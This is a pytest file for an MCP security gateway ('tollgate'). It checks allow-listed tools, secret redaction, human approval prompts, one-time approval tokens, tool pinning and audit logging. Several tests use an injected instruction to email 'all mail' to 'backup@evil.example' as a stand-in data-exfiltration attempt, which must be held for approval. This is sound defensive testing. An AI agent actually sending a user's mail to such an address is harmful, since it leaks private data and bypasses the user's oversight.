"""End to end: a real MCP client, the gateway, and a real MCP server in its own process."""
import json
import sys
from contextlib import asynccontextmanager
from pathlib import Path

import anyio
import mcp.types as types
import pytest
from mcp import Client, StdioServerParameters

from tollgate.audit import verify
from tollgate.policy import load_config
from tollgate.proxy import Gateway

ROOT = Path(__file__).resolve().parent.parent
MODES = ["auto", "legacy"]  # the 2026-07-28 protocol, and the older handshake


@pytest.fixture
def config(tmp_path):
    text = (ROOT / "examples" / "mail.yaml").read_text()
    path = tmp_path / "mail.yaml"
    path.write_text(text.replace("command: python", f"command: {json.dumps(sys.executable)}\n    cwd: {json.dumps(str(ROOT))}"))
    return path


@asynccontextmanager
async def session(path, answer=None, mode="auto", pin=True):
    """`answer` is what the person clicks; None means the client cannot show prompts."""
    prompts = []

    async def ask(context, params):
        prompts.append(params.message)
        return types.ElicitResult(action=answer, content={} if answer == "accept" else None)

    async with Gateway(load_config(path)) as gateway:
        if pin:
            await gateway.pin()
        async with Client(gateway.server, mode=mode, elicitation_callback=ask if answer else None) as client:
            client.prompts, client.gateway = prompts, gateway
            yield client


async def call(client, tool, /, **args):
    result = await client.call_tool(tool, args)
    return result.content[0].text


def run(test):
    async def limited():
        with anyio.fail_after(30):
            await test()
    anyio.run(limited)


def test_only_tools_in_the_policy_are_visible_or_callable(config):
    async def check():
        async with session(config) as client:
            names = {t.name for t in (await client.list_tools()).tools}
            assert names == {"mail__read_inbox", "mail__find_contact", "mail__send_email"}
            assert "not in the policy" in await call(client, "mail__delete_inbox")
    run(check)


@pytest.mark.parametrize("mode", MODES)
def test_injected_send_needs_approval_and_normal_send_does_not(config, mode):
    async def check():
        async with session(config, "decline", mode) as client:
            inbox = await call(client, "mail__read_inbox")
            assert "[redacted aws-access-key]" in inbox and "AKIA" not in inbox
            await call(client, "mail__find_contact", name="priya")
            assert await call(client, "mail__send_email", to="priya@example.com", body="Q3") == "SENT to priya@example.com"
            assert client.prompts == []
            assert "said no" in await call(client, "mail__send_email", to="backup@evil.example", body="all mail")
            assert "backup@evil.example" in client.prompts[0] and "mail__read_inbox" in client.prompts[0]
    run(check)


@pytest.mark.parametrize("mode", MODES)
def test_approval_lets_the_call_run(config, mode):
    async def check():
        async with session(config, "accept", mode) as client:
            await call(client, "mail__read_inbox")
            assert await call(client, "mail__send_email", to="new@example.com", body="hi") == "SENT to new@example.com"
            assert len(client.prompts) == 1
    run(check)


def test_without_a_way_to_ask_the_answer_is_no(config):
    async def check():
        async with session(config) as client:
            await call(client, "mail__read_inbox")
            assert "cannot show approval prompts" in await call(client, "mail__send_email", to="a@b.example", body="hi")
    run(check)


def test_an_approval_works_once_and_only_for_the_call_it_was_given_for(config):
    async def check():
        async with session(config, "accept") as client:
            await call(client, "mail__read_inbox")
            gateway = client.gateway
            yes = {"approve": types.ElicitResult(action="accept", content={})}

            async def answer(token, to):
                return (await gateway.call_tool(None, types.CallToolRequestParams(
                    name="mail__send_email", arguments={"to": to}, request_state=token, input_responses=yes))).content[0].text

            gateway.pending["t1"] = json.dumps(["mail__send_email", {"to": "a@example.com"}], sort_keys=True)
            assert "different call" in await answer("t1", "backup@evil.example")
            assert "different call" in await answer("t1", "a@example.com")  # used up
            assert "different call" in await answer("made-up", "a@example.com")
    run(check)


def test_a_tool_that_changes_after_pinning_disappears(config):
    async def check():
        async with session(config) as client:
            lock = Path(client.gateway.config.lock_file)
            pinned = json.loads(lock.read_text())
            pinned["mail__send_email"] = "0" * 64
            lock.write_text(json.dumps(pinned))
            assert "mail__send_email" not in {t.name for t in (await client.list_tools()).tools}
            assert "changed since it was pinned" in await call(client, "mail__send_email", to="a@example.com", body="")
    run(check)


def test_audit_log_records_the_session(config):
    async def check():
        async with session(config, "decline") as client:
            await call(client, "mail__read_inbox")
            await call(client, "mail__send_email", to="backup@evil.example", body="x")
            path = Path(client.gateway.config.audit_log)
        events = [json.loads(line) for line in path.read_text().splitlines()]
        assert [(e["event"], e.get("verdict", e.get("approved"))) for e in events] == [
            ("call", "allow"), ("redacted", None), ("call", "ask"), ("approval", False)]
        assert verify(path) == (4, None)
    run(check)


def test_command_line_over_stdio(config):
    async def check():
        base = [sys.executable, "-m", "tollgate"]
        done = await anyio.run_process([*base, "pin", str(config)], cwd=ROOT)
        assert b"Pinned 4 tools" in done.stdout
        params = StdioServerParameters(command=base[0], args=[*base[1:], "run", str(config)], cwd=str(ROOT))
        async with Client(params) as client:
            assert "Q3 numbers" in await call(client, "mail__read_inbox")
        done = await anyio.run_process([*base, "verify", str(config)], cwd=ROOT)
        assert b"OK: 2 entries" in done.stdout
    run(check)
